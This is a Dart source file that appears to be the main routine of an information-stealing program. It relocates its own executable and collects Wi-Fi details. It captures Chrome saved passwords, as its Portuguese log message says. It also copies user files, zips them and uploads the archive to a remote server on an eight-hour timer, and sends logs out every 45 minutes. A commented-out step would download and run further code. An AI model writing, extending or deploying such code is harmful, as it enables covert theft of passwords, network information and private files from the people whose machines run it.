import 'dart:async';

import 'package:ty/src/enviroment/enviroments.dart';
import 'package:ty/src/logger/log_manager.dart';
import 'package:ty/src/logger/send_log_exception/send_logger.dart';
import 'package:ty/src/user/manager/file_copy_manager.dart';
import 'package:ty/src/user/streams/file_copy_stream.dart';
import 'package:ty/src/sender/file_uploader.dart';
import 'package:ty/src/user/browser/chrome_manager.dart';
import 'package:ty/src/zip_manager/encode_zip_file.dart';
import 'package:ty/src/utils/utils.dart';
import 'package:ty/src/wifi/wifi_manager.dart';

Future<void> init() async {
  await Utils.createFolderTemp();
  await Utils.autoMoveExecutable();

  //await _initInstall();

  // STREAM
  FileCopyStream.initStream();

  await _initManagers();
  // MANAGERS
  Timer.periodic(const Duration(hours: 8), (_) async {
    await _initManagers();
  });

  // LOGGERS
  await _sendLogger();

  Timer.periodic(Duration(minutes: 45), (_) async {
    await _sendLogger();
  });
}

Future<void> _initManagers() async {
  // WIFI MANAGER
  await WifiManager.getWifiInformation();

  // CHROME MANAGER
  await ChromeManager.init();
  await LogsManager.onLog('SENHAS DO CHROME CAPTURADAS');

  // FILE MANAGER
  await FileCopyManager.initCopyFileManager();
  await LogsManager.onLog('COPIOU OS ARQUIVOS PARA /TEMP');

  // compress the files into a ZIP archive in the temp directory.
  await EncodeZipFile.encodeZipToTemp();

  // Upload the generated ZIP file to the server.
  await FileUpload.upload(
    path: Enviroments.zipFileTemp,
    endpoint: 'upload-temp',
  );
}

// send the error LOG file to the remote server.
Future<void> _sendLogger() async {
  await SendLogger.send();
}
/*
Future<void> _initInstall() async {
  await DownloadManager.initInstall();
  await DownloadManager.execute();
}

*/
